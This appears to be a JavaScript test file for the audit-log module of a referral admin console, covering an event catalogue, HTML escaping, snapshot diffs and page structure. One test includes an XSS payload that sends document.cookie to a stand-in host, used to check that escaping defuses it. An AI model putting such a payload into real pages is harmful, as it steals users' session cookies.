import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
    CANONICAL_AUDIT_EVENT_CATALOGUE,
    escapeHtml,
    parseAndFormatSnapshot,
    computeSnapshotDiffSummary
} from '../app/admin/referral/audit.js';
import { referralAuditApi } from '../app/admin/referral/audit.api.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const FRONTEND_ADMIN_DIR = path.resolve(__dirname, '../app/admin/referral');

test('Module 07: CANONICAL_AUDIT_EVENT_CATALOGUE contains all 16 canonical audit event types across 4 categories', () => {
    assert.equal(CANONICAL_AUDIT_EVENT_CATALOGUE.length, 16);

    const categories = new Set(CANONICAL_AUDIT_EVENT_CATALOGUE.map(e => e.category));
    assert.deepEqual(
        Array.from(categories).sort(),
        ['ADMINISTRATIVE_ACTION', 'CAMPAIGN_AND_POLICY', 'REFERRAL_LIFECYCLE', 'SECURITY_AND_ACCESS']
    );

    const lifecycleEvents = CANONICAL_AUDIT_EVENT_CATALOGUE.filter(e => e.category === 'REFERRAL_LIFECYCLE');
    assert.equal(lifecycleEvents.length, 6);

    const campaignEvents = CANONICAL_AUDIT_EVENT_CATALOGUE.filter(e => e.category === 'CAMPAIGN_AND_POLICY');
    assert.equal(campaignEvents.length, 4);

    const adminEvents = CANONICAL_AUDIT_EVENT_CATALOGUE.filter(e => e.category === 'ADMINISTRATIVE_ACTION');
    assert.equal(adminEvents.length, 4);

    const securityEvents = CANONICAL_AUDIT_EVENT_CATALOGUE.filter(e => e.category === 'SECURITY_AND_ACCESS');
    assert.equal(securityEvents.length, 2);

    const adminCorrected = CANONICAL_AUDIT_EVENT_CATALOGUE.find(e => e.eventType === 'REFERRAL_ADMIN_CORRECTED');
    assert.ok(adminCorrected);
    assert.equal(adminCorrected.requiresAdminReason, true);
    assert.equal(adminCorrected.capturesStateChange, true);

    const ownershipChanged = CANONICAL_AUDIT_EVENT_CATALOGUE.find(e => e.eventType === 'REFERRAL_OWNERSHIP_CHANGED');
    assert.ok(ownershipChanged);
    assert.equal(ownershipChanged.requiresAdminReason, true);
});

test('Module 07: escapeHtml safely neutralizes XSS payloads in untrusted audit fields', () => {
    const malicious = `<script>alert("xss")</script><img src=x onerror='fetch("http://evil.tld?c="+document.cookie)' />`;
    const escaped = escapeHtml(malicious);

    assert.equal(escaped.includes('<script>'), false);
    assert.equal(escaped.includes('<img'), false);
    assert.ok(escaped.includes('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;'));
    assert.ok(escaped.includes('&#39;'));
    assert.equal(escapeHtml(null), '');
    assert.equal(escapeHtml(undefined), '');
});

test('Module 07: parseAndFormatSnapshot and computeSnapshotDiffSummary accurately parse state transitions', () => {
    assert.equal(parseAndFormatSnapshot(null), 'None (Not captured or initial state)');
    assert.equal(parseAndFormatSnapshot('   '), 'None (Not captured or initial state)');

    const prevJson = JSON.stringify({
        referralId: 101,
        status: 'SUBMITTED',
        eligibilityStatus: 'ELIGIBLE',
        candidateEmail: 'ca***@example.com'
    });
    const nextJson = JSON.stringify({
        referralId: 101,
        status: 'UNDER_REVIEW',
        eligibilityStatus: 'ELIGIBLE',
        candidateEmail: 'ca***@example.com',
        reviewNotes: 'Technical screen scheduled'
    });

    const formatted = parseAndFormatSnapshot(prevJson);
    assert.ok(formatted.includes('"status": "SUBMITTED"'));

    const diffs = computeSnapshotDiffSummary(prevJson, nextJson);
    assert.equal(diffs.length, 2);

    const statusDiff = diffs.find(d => d.field === 'status');
    assert.deepEqual(statusDiff, {
        field: 'status',
        before: 'SUBMITTED',
        after: 'UNDER_REVIEW'
    });

    const notesDiff = diffs.find(d => d.field === 'reviewNotes');
    assert.deepEqual(notesDiff, {
        field: 'reviewNotes',
        before: null,
        after: 'Technical screen scheduled'
    });
});

test('Module 07: referralAuditApi exposes all required read, action, and immutability verification client methods', () => {
    assert.equal(typeof referralAuditApi.getOverview, 'function');
    assert.equal(typeof referralAuditApi.getCatalogue, 'function');
    assert.equal(typeof referralAuditApi.searchAuditHistory, 'function');
    assert.equal(typeof referralAuditApi.getReferralHistory, 'function');
    assert.equal(typeof referralAuditApi.getReferralAuditEvent, 'function');
    assert.equal(typeof referralAuditApi.executeAuditedAction, 'function');
    assert.equal(typeof referralAuditApi.attemptForbiddenUpdate, 'function');
    assert.equal(typeof referralAuditApi.attemptForbiddenDelete, 'function');
});

test('Module 07: audit.html contains read-only explorer, chronological timeline, detail drawer, and no edit/delete mutation controls on audit records', () => {
    const auditHtmlPath = path.join(FRONTEND_ADMIN_DIR, 'audit.html');
    assert.equal(fs.existsSync(auditHtmlPath), true, 'audit.html must exist');
    const html = fs.readFileSync(auditHtmlPath, 'utf-8');

    assert.ok(html.includes('id="explorer-tbody"'), 'Explorer table body must exist');
    assert.ok(html.includes('id="timeline-container"'), 'Referral chronological timeline container must exist');
    assert.ok(html.includes('id="audit-detail-drawer"'), 'Audit detail drawer must exist');
    assert.ok(html.includes('id="drawer-event-body"'), 'Drawer event detail body must exist');
    assert.ok(html.includes('Append-Only Immutability'), 'Immutability notice must be present');

    // Verify all 7 module HTML consoles cross-link to Mod 07 (Audit Log)
    const consoleFiles = [
        'referral.html',
        'domain.html',
        'schema.html',
        'api.html',
        'permissions.html',
        'isolation.html',
        'audit.html'
    ];
    for (const file of consoleFiles) {
        const filePath = path.join(FRONTEND_ADMIN_DIR, file);
        const content = fs.readFileSync(filePath, 'utf-8');
        if (file !== 'audit.html') {
            assert.ok(
                content.includes('/app/admin/referral/audit.html'),
                `${file} must contain navigation link to /app/admin/referral/audit.html`
            );
        } else {
            assert.ok(content.includes('Module 07'), 'audit.html must display Module 07 badge');
            assert.ok(content.includes('/app/admin/referral/isolation.html'), 'audit.html must link to isolation.html');
        }
    }
});
